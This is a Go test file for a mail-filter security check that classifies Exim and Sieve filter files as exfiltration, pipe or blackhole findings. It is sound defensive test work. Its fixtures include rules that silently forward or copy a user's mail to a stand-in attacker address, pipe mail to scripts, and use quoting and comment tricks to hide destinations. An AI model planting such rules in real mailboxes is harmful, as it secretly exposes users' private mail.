package checks

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
	"github.com/pidginhost/csm/internal/config"
)

// Exim picks the language of a filter file from its first line. The wanted
// column is what exim -bf does with the same file: the finding, and whether
// the mailbox keeps its own copy.
func TestEximFilterFileKinds(t *testing.T) {
	const (
		redirect = "require [\"copy\"];\nredirect :copy \"evil@drop.example\";\n"
		deliver  = "\nunseen deliver evil@drop.example\n"
		into     = "require [\"copy\",\"fileinto\"];\nredirect :copy \"evil@drop.example\";\n"
	)
	for content, want := range map[string]string{
		"# Exim filter" + deliver:                                                 "email_filter_exfil kept",
		"\n\t #EXIM \tFilter-x" + deliver:                                         "email_filter_exfil kept",
		"# Sieve filter\n" + redirect:                                             "email_filter_exfil kept",
		"#sieveFILTER\n" + redirect:                                               "email_filter_exfil kept",
		"\n\n \t#\tSieve \t filter-x\n" + redirect:                                "email_filter_exfil kept",
		"# Sieve filter\n" + into + "keep; discard;":                              "email_filter_exfil kept",
		"# Sieve filter\n" + into + "fileinto \"/home/u/mail/x/\";":               "email_filter_exfil",
		"# Sieve filter\n" + into + "fileinto \"/home/u/mail/example.com/bob/\";": "email_filter_exfil kept",
		"# Sieve filter\n" + into + "fileinto :copy \"/tmp/x\";":                  "email_filter_exfil kept",
		"# Sieve filter\n" + into + "discard;":                                    "email_filter_exfil",
		"# Sieve filter\n" + into + "fileinto \"/dev/null\";":                     "email_filter_exfil",
		"# Sieve filter\n" + into + "fileinto \"/dev/../dev/null\";":              "email_filter_exfil",
		"# Sieve filter\n" + into + "fileinto \"$home/mail/INBOX\";":              "email_filter_exfil",
		"# Sieve filter\nrequire \"vacation\";\nvacation \"away\";":               "",
		"# Sieve filter\n":    "",
		"evil@drop.example\n": "email_filter_exfil",
		"# list\n\nbob@example.com, \"a,b\"@drop.example\n": "email_filter_exfil kept",
		// Exim can join an open quote, comment or backslash with the next lines,
		// so nothing after it is proof of a copy, or of a local address.
		"x@example.com (\nevil@drop.example\n":                    "email_filter_exfil",
		"\"a,b\"@drop.example (@example.com\n":                    "email_filter_exfil",
		"/home/u/mail/example.com/bob/\\\n#, evil@drop.example\n": "email_filter_exfil",
		"bob@example.com (\\\n#), evil@drop.example\n":            "email_filter_exfil",
		"bob@example.com, \"a\nb\"@drop.example\n":                "email_filter_exfil", // refused
		"Bob <bob@example.com>, \"b, c\"@example.com\n":           "",
		"bob@example.com (Bob)\n":                                 "email_filter_exfil", // unproven
		":fail: it's closed (for good\n":                          "",
		"# \u017fieve filter\nevil@drop.example\n":                "email_filter_exfil",
		"\ufeff# Exim filter" + deliver:                           "email_filter_exfil", // refused
		// Exim ignores an item that starts with "#", and the rest of that line.
		"evil@drop.example, #, /home/u/mail/example.com/bob/\n": "email_filter_exfil",
		"evil@drop.example, #x, bob@example.com\n":              "email_filter_exfil",
		"evil@drop.example, # it\"s (\nbob@example.com\n":       "email_filter_exfil", // unproven
		"bob@example.com, # evil@drop.example, \"it's (\\\n":    "email_filter_exfil", // unproven
		// A broken item can hold the ones after it, so those prove no copy, but
		// they count as destinations. Exim drops it, or refuses the list.
		"evil@drop.example, bob@example.com\n":                         "email_filter_exfil kept",
		"evil@drop.example\n:fail: x, bob@example.com\n":               "email_filter_exfil",
		"evil@drop.example, :fail: x, bob@example.com\n":               "email_filter_exfil",
		"evil@drop.example, :fail: x\nbob@example.com\n":               "email_filter_exfil",
		"evil@drop.example, :fail: x, /home/u/mail/example.com/bob/\n": "email_filter_exfil",
		"evil@drop.example, #a@example.com, bob@example.com\n":         "email_filter_exfil",
		"<sam, bob@example.com, x>, evil@drop.example\n":               "email_filter_exfil",
		"<sam, /home/u/mail/example.com/bob/, x>, evil@drop.example\n": "email_filter_exfil",
		"@example.com, bob@example.com, evil@drop.example\n":           "email_filter_exfilemail_filter_exfil",
		"<sam,:fail: x>\nsam@example.com\nevil@drop.example\n":         "email_filter_exfil",
		"evil@drop.example, #x\nbob@example.com\n":                     "email_filter_exfil kept",
		"<sam,:fail: x>, \"|/home/u/x.sh\"\n":                          "email_filter_pipe",
		"sam@example.com, :fail: x, bob@example.com\n":                 "",
		":fail: no such user,\n ask evil@drop.example\n":               "",
		// It expands nothing in a list.
		"evil@drop.example, $local_part@example.com\n":                     "email_filter_exfil",
		":include:/home/u/list\n":                                          "email_filter_exfil",
		"bob@example.com, \"|/home/u/x.sh a,b\"\n":                         "email_filter_pipe",
		"|/usr/local/cpanel/bin/autorespond <evil@drop.example>\n":         "email_filter_pipe",
		"\"|/usr/local/cpanel/bin/boxtrapper x\"@drop.example\n":           "email_filter_pipe",
		"\"|/usr/local/cpanel/bin/boxtrapper\\ x@drop.example\"\n":         "email_filter_pipe",
		"\"/x\\(Bob <evil@drop.example>\"\n":                               "email_filter_exfil",
		"/x/@drop.example\n":                                               "email_filter_exfil",
		":blackhole:\n":                                                    "email_filter_blackhole",
		"/dev/null\n":                                                      "email_filter_blackhole",
		"evil@drop.example\n/dev/../dev/null\n":                            "email_filter_exfil",
		"evil@drop.example\n/home/u/mail/example.com/bob/\n":               "email_filter_exfil kept",
		":fail: ask, evil@drop.example\n":                                  "",
		"bob@example.com\n # evil@drop.example\n":                          "",
		"\"|/usr/local/cpanel/bin/autorespond bob@example.com /home/u\"\n": "",
		"/home/u/mail/example.com/bob/\n":                                  "",
		"":                                                                 "",
		"# Exim filter - auto-generated by cPanel.\nheaders charset \"UTF-8\"\n\nif not first_delivery and error_message then finish endif\n": "",
	} {
		rules, err := parseEximFilterFile(content)
		if err != nil {
			t.Fatal(err)
		}
		got := ""
		for _, f := range scoreFilterRules(rules, filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}, map[string]bool{"example.com": true}, nil) {
			got += f.check
			if f.retainsLocalCopy {
				got += " kept"
			}
		}
		if got != want {
			t.Errorf("%q = %q, want %q", content, got, want)
		}
	}
	for _, head := range []string{"# Exim filter\n", "# Sieve filter\n", ""} {
		if _, err := parseEximFilterFile(head + strings.Repeat("\n", maxFilterScriptBytes+1)); err == nil {
			t.Errorf("%q: an oversized file was read as clean", head)
		}
	}
}

func TestCheckMailFiltersReadsEveryFileKind(t *testing.T) {
	for name, content := range map[string]string{
		"sieve": "# Sieve filter\nrequire [\"copy\"];\nredirect :copy \"evil@drop.example\";\ndiscard;\n",
		"list":  "evil@drop.example\n",
	} {
		t.Run(name, func(t *testing.T) {
			withTestStore(t)
			path := "/home/u/etc/example.com/bob/filter"
			withMockOS(t, &mockOS{
				glob: func(pattern string) ([]string, error) {
					if pattern == filepath.Join("/home", "*", "etc", "*", "*", "filter") {
						return []string{path}, nil
					}
					return nil, nil
				},
				stat: func(string) (os.FileInfo, error) { return fakeFileInfo{name: "filter"}, nil },
				readFile: func(name string) ([]byte, error) {
					switch name {
					case "/etc/localdomains":
						return []byte("example.com\n"), nil
					case path:
						return []byte(content), nil
					}
					return nil, os.ErrNotExist
				},
			})
			got := CheckMailFilters(context.Background(), &config.Config{}, nil)
			if len(got) != 1 || got[0].Check != "email_filter_exfil" || got[0].Severity != alert.Critical || MailFilterDestination(got[0]) != "evil@drop.example" {
				t.Fatalf("findings = %+v", got)
			}
		})
	}
}
